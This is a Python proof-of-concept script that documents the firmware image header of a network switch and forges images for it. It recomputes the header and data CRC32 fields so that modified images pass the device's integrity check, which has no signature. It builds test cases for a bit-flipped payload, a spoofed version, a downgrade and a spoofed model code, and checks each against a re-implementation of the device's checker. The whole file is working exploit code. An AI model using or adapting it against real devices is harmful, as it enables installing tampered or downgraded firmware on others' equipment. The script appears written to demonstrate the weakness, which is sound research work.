#!/usr/bin/env python3
"""Forge GS1900-10HP firmware images and predict the verdict of the device-side checker.

Image format of runtime-*.bix (all multi-byte fields big-endian), as read by
sal_sys_fwImageCrc32_check / sal_sys_fwImageVer_check in /sqfs/lib/libsal.so.0.0:

  0x00 u32 magic        0x83800000        (fds_sys_firmwareMagicNumber_ret, libfds.so.0.0+0x58c0)
  0x04 u32 header CRC32  zlib.crc32 over bytes 0x00..0x3F with this field zeroed
  0x08 u32 time stamp
  0x0C u32 data length   covers everything after the 64-byte header, incl. the "VERS" trailer
  0x10 u32 load address  0x80000000
  0x14 u32 entry point
  0x18 u32 data CRC32    zlib.crc32 over data[0x40 : 0x40 + data length]
  0x1C u08 OS, u08 CPU, u08 type, u08 compression   (5, 5, 2, 1 = Linux/MIPS/kernel/gzip)
  0x20 char[32] image name "V2.90.4"
  0x40 gzip(kernel image with built-in initramfs) ... "VERS\nV2.90(<model>.n) | <date>\n" ...

There is no signature, MAC or key material anywhere in the header: recomputing the two CRC32
values is all it takes to make an arbitrarily modified image pass as "valid".

Usage: imageforge.py <vendor.bix> <outdir>
"""
import hashlib
import struct
import sys
import zlib
from pathlib import Path

MAGIC = 0x83800000
HDR_LEN = 64
RET = {0: "0 (ACCEPTED)", 0x2C: "0x2c (CRC check failed)", 0x2D: "0x2d (bad magic -> web: Invalid image signature)",
       0x248: "0x248 (cannot open)", 0x249: "0x249 (short read of trailer)", 0x24A: "0x24a (seek failed)",
       0x254: "0x254 (NULL path)", 0x30: "0x30 (model/version check failed)"}


def restamp(b, fix_hdr=True, fix_data=True):
    b = bytearray(b)
    if fix_data:
        n = struct.unpack(">I", b[0x0C:0x10])[0]
        b[0x18:0x1C] = struct.pack(">I", zlib.crc32(bytes(b[0x40:0x40 + n])) & 0xFFFFFFFF)
    if fix_hdr:
        b[0x04:0x08] = b"\0\0\0\0"
        b[0x04:0x08] = struct.pack(">I", zlib.crc32(bytes(b[:HDR_LEN])) & 0xFFFFFFFF)
    return bytes(b)


def crc32_check(data):
    """Python re-implementation of sal_sys_fwImageVer/Crc32_check's magic + CRC part."""
    if struct.unpack(">I", data[:4])[0] != MAGIC:
        return 0x2D
    hdr = bytearray(data[:HDR_LEN])
    stored, hdr[4:8] = struct.unpack(">I", hdr[4:8])[0], b"\0\0\0\0"
    if zlib.crc32(bytes(hdr)) & 0xFFFFFFFF != stored:
        return 0x2C
    n = struct.unpack(">I", data[0x0C:0x10])[0]
    if zlib.crc32(data[0x40:0x40 + n]) & 0xFFFFFFFF != struct.unpack(">I", data[0x18:0x1C])[0]:
        return 0x2C
    return 0


def main():
    src, out = Path(sys.argv[1]), Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)
    orig = src.read_bytes()
    n = struct.unpack(">I", orig[0x0C:0x10])[0]
    assert n == len(orig) - HDR_LEN, "length field does not cover the whole payload"
    flip_at = 0x40 + 0x2000                       # inside the gzip'ed kernel/initramfs stream
    line = b"V2.90(AAZI.4) | 11/11/2026"
    assert orig.count(line) == 2          # the trailer lists every model code twice

    def flipped(b, at):
        b = bytearray(b)
        b[at] ^= 0x01
        return bytes(b)

    cases = [
        ("01_vendor.bix", orig, "untouched vendor image"),
        ("02_bitflip_nocrc.bix", flipped(orig, flip_at), "payload bit flipped at 0x%x, CRC fields left as shipped" % flip_at),
        ("03_forged.bix", restamp(flipped(orig, flip_at)), "same bit flip + both CRC32 fields recomputed (no key needed)"),
        ("04_forged_hdrwrong.bix", restamp(flipped(orig, flip_at), fix_hdr=False), "forged, header CRC deliberately stale"),
        ("05_badmagic.bix", restamp(struct.pack(">I", 0x83800001) + orig[4:]),
         "magic 0x83800000 -> 0x83800001, CRCs recomputed"),
        ("06_version_spoof.bix",
         restamp(flipped(orig, flip_at).replace(line, b"V9.99(AAZI.9) | 11/11/2026")),
         "bit flip + trailer version line changed to V9.99(AAZI.9) (defeats the version floor)"),
        ("07_downgrade.bix", restamp(orig.replace(line, b"V2.90(AAZI.3) | 11/11/2026")),
         "payload untouched, trailer version line lowered to V2.90(AAZI.3), CRCs recomputed"),
        ("08_model_spoof.bix", restamp(orig.replace(line, b"V2.90(ZZZZ.4) | 11/11/2026")),
         "payload untouched, model code in the trailer line changed to ZZZZ, CRCs recomputed"),
    ]
    rows = []
    for name, data, note in cases:
        assert len(data) == len(orig)
        (out / name).write_bytes(data)
        v = crc32_check(data)
        diff = sum(1 for x, y in zip(data, orig) if x != y)
        rows.append("%-24s size=%d sha256=%s bytes_diff=%d predicted_crc32_check=%s  %s"
                    % (name, len(data), hashlib.sha256(data).hexdigest()[:16], diff, RET[v], note))
    # Self-check: restamping the vendor image must reproduce it byte for byte.
    assert restamp(orig) == orig, "restamp() does not round-trip the vendor image"
    rows.append("self-check: restamp(vendor) == vendor (byte-for-byte)")
    assert crc32_check(orig) == 0 and crc32_check(cases[1][1]) == 0x2C and crc32_check(cases[2][1]) == 0
    text = "\n".join(rows) + "\n"
    (out / "forge_summary.txt").write_text(text)
    sys.stdout.write(text)


if __name__ == "__main__":
    main()
